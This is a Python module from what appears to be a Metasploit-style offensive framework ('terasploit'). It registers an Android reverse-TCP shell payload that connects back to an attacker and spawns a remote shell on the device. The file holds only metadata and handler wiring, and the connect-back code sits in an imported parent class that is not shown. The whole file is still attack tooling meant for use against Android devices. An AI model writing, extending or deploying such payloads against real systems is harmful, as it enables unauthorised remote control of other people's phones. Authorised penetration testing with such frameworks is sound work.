from collections.abc import Sequence

from extension.payload.android.reverse_tcp import AndroidReverseTCP
from libs.arch import ARCH_DALVIK
from libs.platform import PLATFORM_ANDROID
from terasploit.module.payload import (
    SINGLE,
    PayloadHandler,
)


class TerasploitModule(AndroidReverseTCP):
    """Android payload for quasarix session via reverse tcp connection."""

    NAME: str = "Android Reverse Shell (Single)"
    DESCRIPTION: str = "Connect back to attacker and spawn a quasarix shell."
    AUTHOR: Sequence = ["4steroth"]
    LICENSE: str = "BSD-3-CLAUSE"
    VERSION: str = "1.0"
    RANK: str = "normal"
    REFERENCES: Sequence = []
    PAYLOAD_TYPE: str = SINGLE
    HANDLER: object = PayloadHandler.QuasarixReverseTCP
    ARCH: Sequence = [ARCH_DALVIK]
    PLATFORM: Sequence = [PLATFORM_ANDROID]
